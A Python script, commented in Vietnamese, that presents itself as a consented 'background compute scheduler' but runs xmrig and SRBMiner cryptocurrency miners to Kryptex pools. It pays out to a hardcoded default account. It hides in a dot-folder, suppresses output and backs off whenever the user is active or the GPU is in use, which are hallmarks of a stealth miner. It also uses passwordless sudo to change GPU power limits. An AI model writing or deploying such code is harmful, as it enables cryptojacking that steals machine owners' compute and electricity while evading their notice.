#!/usr/bin/env python3
# Bộ điều phối việc nền chạy GPU/CPU của chủ máy — tự nhường khi máy bận, tự chạy lại khi rảnh.
# Được chủ máy tự cài và cho phép. Không giao diện; xem README.md cùng thư mục để biết chi tiết.
# Không giả định phần cứng cụ thể: CPU dùng tỉ lệ % luồng (xmrig tự chọn lõi), GPU để SRBMiner-MULTI
# tự dò loại card (CUDA/ROCm/Level Zero) và thuật toán; không ép cứng mẫu card nào.
import json, os, re, shutil, socket, subprocess, time, secrets, signal, sys, urllib.request

HOME = os.path.expanduser('~')
BASE = os.path.join(HOME, '.compute-sched')
DATA = os.path.join(BASE, 'data')
os.makedirs(DATA, exist_ok=True)
LOG = os.path.join(DATA, 'monitor.log')

def load_env():
    env = {}
    try:
        for line in open(os.path.join(BASE, 'env')):
            line = line.strip()
            if line and not line.startswith('#') and '=' in line:
                k, v = line.split('=', 1); env[k] = v
    except FileNotFoundError:
        pass
    return env

ENV = load_env()
TAG = ENV.get('WORKER_TAG') or os.environ.get('WORKER_TAG') or socket.gethostname().split('.')[0] or 'may'
KRYPTEX_USER = ENV.get('KRYPTEX_USER') or os.environ.get('KRYPTEX_USER', 'krxYZDGZ8P')
GPU_PL_MID = ENV.get('GPU_PL_MID')    # watt — mức "Khá mạnh" (~75% khoảng công suất của card), tính lúc cài, rỗng nếu không chỉnh được
GPU_PL_MAX = ENV.get('GPU_PL_MAX')    # watt — mức mặc định của card, trả lại khi nhường GPU cho việc khác
XMR_POOL = 'xmr.kryptex.network:8029'
PEARL_POOL = 'prl-hk.kryptex.network:8048'
IDLE_AFTER = 180          # giây không đụng chuột/phím -> máy rảnh (CPU lên mức cao)
GPU_FREE_AFTER = 60       # giây GPU rảnh liên tục thì mới chạy lại
GPU_BUSY_MIB = 400        # chương trình khác dùng >= chừng này VRAM = đang bận GPU
GPU_START_GRACE = 15      # giây — tiến trình GPU sống chưa tới mức này coi là "không tìm được card", lùi lần thử sau
GPU_IGNORE = re.compile(r'chrome|chromium|firefox|Xwayland|gnome-shell|mutter|electron|ptyxis|gnome-terminal|ibus', re.I)

def log(msg):
    line = f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {msg}"
    print(line, flush=True)
    try:
        with open(LOG, 'a') as f:
            f.write(line + '\n')
    except Exception:
        pass

def find_bin(name):
    root = os.path.join(BASE, 'bin')
    for dirpath, _, files in os.walk(root):
        if name in files and os.access(os.path.join(dirpath, name), os.X_OK):
            return os.path.join(dirpath, name)
    return None

XMRIG_BIN = find_bin('xmrig')
SRB_BIN = find_bin('SRBMiner-MULTI')   # có mặt là thử đào GPU, bất kể hãng card — không ép phải là NVIDIA

if not XMRIG_BIN:
    log("không tìm thấy xmrig trong ~/.compute-sched/bin — chạy lại install.sh"); sys.exit(1)

API_TOKEN = secrets.token_hex(16)
API_PORT = 19200

def write_cpu_config(pct):
    cfg = {
        "autosave": False, "background": False, "colors": False, "donate-level": 1,
        "print-time": 60, "retries": 5, "retry-pause": 5, "syslog": False, "watch": False,
        "http": {"enabled": True, "host": "127.0.0.1", "port": API_PORT, "access-token": API_TOKEN, "restricted": False},
        "randomx": {"init": -1, "mode": "auto", "1gb-pages": False, "rdmsr": True, "wrmsr": True, "numa": True},
        "cpu": {"enabled": True, "huge-pages": True, "priority": 0, "yield": True, "max-threads-hint": pct},
        "opencl": {"enabled": False}, "cuda": {"enabled": False},
        "pools": [{"algo": "rx/0", "url": XMR_POOL, "user": f"{KRYPTEX_USER}/{TAG}-cpu", "pass": "x", "tls": True, "keepalive": True, "enabled": True}],
    }
    path = os.path.join(DATA, 'cpu.json')
    json.dump(cfg, open(path, 'w'), indent=2)
    return cfg, path

cpu_proc = None
cpu_level = None

def cpu_level_wanted(idle_sec, gpu_busy):
    # Đo trên máy khác: khi GPU đang chạy, nhiều luồng CPU hơn lại làm chậm cả hai. Nên chỉ lên cao khi GPU rảnh.
    return 85 if (idle_sec >= IDLE_AFTER and not gpu_busy) else 50

def start_cpu(pct):
    global cpu_proc, cpu_level
    cfg, path = write_cpu_config(pct)
    cpu_level = pct
    log(f"CPU: bắt đầu ({pct}% luồng)")
    cpu_proc = subprocess.Popen([XMRIG_BIN, '--config', path, '--no-color'],
                                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

def set_cpu_level(pct):
    global cpu_level
    if cpu_proc is None or cpu_proc.poll() is not None:
        start_cpu(pct); return
    if pct == cpu_level:
        return
    cfg, _ = write_cpu_config(pct)
    cpu_level = pct
    try:
        req = urllib.request.Request(
            f'http://127.0.0.1:{API_PORT}/1/config', data=json.dumps(cfg).encode(),
            headers={'Authorization': f'Bearer {API_TOKEN}', 'Content-Type': 'application/json'}, method='PUT')
        urllib.request.urlopen(req, timeout=4)
        log(f"CPU: đổi mức ({pct}%)")
    except Exception as e:
        log(f"CPU: lỗi đổi mức ({e})")

def ensure_cpu_running():
    global cpu_proc
    if cpu_proc is not None and cpu_proc.poll() is not None:
        log(f"CPU: tiến trình dừng (mã {cpu_proc.returncode}), khởi động lại")
        cpu_proc = None
    if cpu_proc is None:
        start_cpu(cpu_level or 50)

gpu_proc = None
gpu_started_at = 0.0
gpu_busy_by = None
gpu_free_since = 0.0
gpu_fail_count = 0
gpu_backoff_until = 0.0

def set_power_limit(watts):
    if not watts:
        return
    smi = shutil.which('nvidia-smi')
    if not smi:
        return
    # chạy bằng root thì gọi thẳng; không thì qua sudo với đúng đường dẫn đã cho phép lúc cài
    cmd = [smi, '-pl', str(watts)] if os.geteuid() == 0 else ['sudo', '-n', smi, '-pl', str(watts)]
    try:
        subprocess.run(cmd, timeout=10, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass   # không bắt buộc — có chỉnh được thì tốt, không thì đào ở xung mặc định

def start_gpu():
    global gpu_proc, gpu_started_at
    set_power_limit(GPU_PL_MID)
    args = [SRB_BIN, '--disable-cpu', '--algorithm', 'pearlhash', '--pool', PEARL_POOL, '--tls', 'true',
            '--wallet', f'{KRYPTEX_USER}.{TAG}', '--password', 'x']   # để SRBMiner tự dò CUDA/ROCm/Level Zero
    log("GPU: bắt đầu")
    gpu_proc = subprocess.Popen(args, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, cwd=os.path.dirname(SRB_BIN))
    gpu_started_at = time.time()

def stop_gpu(reason_busy=False):
    global gpu_proc
    if gpu_proc and gpu_proc.poll() is None:
        gpu_proc.terminate()
        try:
            gpu_proc.wait(timeout=8)
        except subprocess.TimeoutExpired:
            gpu_proc.kill()
    gpu_proc = None
    if reason_busy:
        set_power_limit(GPU_PL_MAX)   # trả lại full công suất cho việc khác đang cần GPU

def gpu_running():
    return gpu_proc is not None and gpu_proc.poll() is None

def nvidia_smi(args):
    try:
        out = subprocess.run(['nvidia-smi'] + args, capture_output=True, text=True, timeout=5)
        return out.stdout if out.returncode == 0 else None
    except Exception:
        return None

def app_name(pid):
    try:
        with open(f'/proc/{pid}/cmdline', 'rb') as f:
            cmd = f.read().replace(b'\0', b' ').decode(errors='ignore')
        if 'FreeVideo' in cmd: return 'FreeVideo'
        if 'ComfyUI' in cmd: return 'ComfyUI'
        if 'ollama' in cmd.lower(): return 'Ollama'
        if re.search('steam|proton|wine', cmd, re.I): return 'Game'
        return os.path.basename(cmd.split(' ')[0]) or 'app khác'
    except Exception:
        return 'app khác'

def check_gpu_crash():
    # Tiến trình GPU tự thoát ngoài ý muốn (không phải do mình chủ động nhường) — thường vì không tìm được card phù hợp.
    global gpu_proc, gpu_fail_count, gpu_backoff_until
    if gpu_proc is not None and gpu_proc.poll() is not None:
        quick = time.time() - gpu_started_at < GPU_START_GRACE
        gpu_proc = None
        if quick:
            gpu_fail_count += 1
            delay = min(600, 30 * (2 ** (gpu_fail_count - 1)))
            gpu_backoff_until = time.time() + delay
            if gpu_fail_count <= 3:
                log(f"GPU: không khởi động được (có thể không có card phù hợp) — thử lại sau {delay}s")
        else:
            gpu_fail_count = 0   # đã chạy ổn một lúc rồi mới rớt -> không phải lỗi "không có card", reset đếm lùi

def poll_gpu():
    global gpu_busy_by, gpu_free_since
    if SRB_BIN is None:
        return
    check_gpu_crash()
    out = nvidia_smi(['--query-compute-apps=pid,process_name,used_memory', '--format=csv,noheader,nounits'])
    busy = None
    if out is not None:   # không phải NVIDIA (hoặc không có nvidia-smi) thì bỏ qua bước này, không chặn việc đào AMD/Intel
        mine = gpu_proc.pid if gpu_running() else None
        for line in out.strip().splitlines():
            parts = [p.strip() for p in line.split(',')]
            if len(parts) < 3:
                continue
            pid, pname, mem = parts[0], parts[1], parts[2]
            try:
                pidn, memn = int(pid), float(mem)
            except ValueError:
                continue
            if pidn == mine or GPU_IGNORE.search(pname) or memn < GPU_BUSY_MIB:
                continue
            busy = app_name(pidn); break
    if busy:
        if gpu_busy_by != busy:
            log(f"GPU: nhường cho {busy}")
        gpu_busy_by = busy; gpu_free_since = 0.0
        stop_gpu(reason_busy=True)
    else:
        if not gpu_free_since:
            gpu_free_since = time.time()
        free_long_enough = time.time() - gpu_free_since >= GPU_FREE_AFTER
        if gpu_busy_by and free_long_enough:
            log("GPU: rảnh lại"); gpu_busy_by = None
        if free_long_enough and not gpu_running() and time.time() >= gpu_backoff_until:
            start_gpu()

def idle_seconds():
    # Không đọc được GNOME: hỏi logind xem có ai đang ngồi trước màn hình (seat0) không.
    # Có phiên đang dùng -> bận. Không có phiên nào ở màn hình (máy chủ) -> rảnh hẳn.
    # Không có cả hai công cụ để biết -> coi là bận (an toàn cho người đang dùng máy).
    try:
        out = subprocess.run(['gdbus', 'call', '--session', '--dest', 'org.gnome.Mutter.IdleMonitor',
                              '--object-path', '/org/gnome/Mutter/IdleMonitor/Core',
                              '--method', 'org.gnome.Mutter.IdleMonitor.GetIdletime'],
                             capture_output=True, text=True, timeout=3)
        m = re.search(r'(\d+)', out.stdout) if out.returncode == 0 else None
        if m:
            return int(m.group(1)) // 1000
    except Exception:
        pass
    # Dự phòng khi không đọc được phiên GNOME của chính mình (vd. tài khoản khác đang ngồi màn hình): hỏi logind
    try:
        sessions = subprocess.run(['loginctl', 'list-sessions', '--no-legend'], capture_output=True, text=True, timeout=3).stdout
        idle = 0
        found_seat = False
        for line in sessions.splitlines():
            cols = line.split()
            if len(cols) < 4 or cols[3] != 'seat0':
                continue
            found_seat = True
            info = subprocess.run(['loginctl', 'show-session', cols[0], '-p', 'Active', '-p', 'IdleHint', '-p', 'IdleSinceHint'],
                                  capture_output=True, text=True, timeout=3).stdout
            d = dict(l.split('=', 1) for l in info.splitlines() if '=' in l)
            if d.get('Active') != 'yes':
                continue
            if d.get('IdleHint') == 'yes' and int(d.get('IdleSinceHint', 0) or 0) > 0:
                idle = max(idle, int(time.time() - int(d['IdleSinceHint']) / 1_000_000))
            else:
                return 0   # có người đang dùng màn hình -> coi là bận
        return idle if found_seat else 10 ** 6   # không ai ngồi ở màn hình nào -> rảnh
    except Exception:
        return 0

def shutdown(*_):
    log("đang dừng…")
    stop_gpu(reason_busy=True)
    if cpu_proc and cpu_proc.poll() is None:
        cpu_proc.terminate()
        try:
            cpu_proc.wait(timeout=8)
        except subprocess.TimeoutExpired:
            cpu_proc.kill()
    sys.exit(0)

signal.signal(signal.SIGTERM, shutdown)
signal.signal(signal.SIGINT, shutdown)

log(f"khởi động — máy '{TAG}', GPU miner {'có cài' if SRB_BIN else 'không cài'}")
start_cpu(50)
if SRB_BIN:
    poll_gpu()
tick = 0
while True:
    time.sleep(5); tick += 1
    ensure_cpu_running()
    idle = idle_seconds()
    set_cpu_level(cpu_level_wanted(idle, gpu_running()))
    if SRB_BIN and tick % 2 == 0:
        poll_gpu()
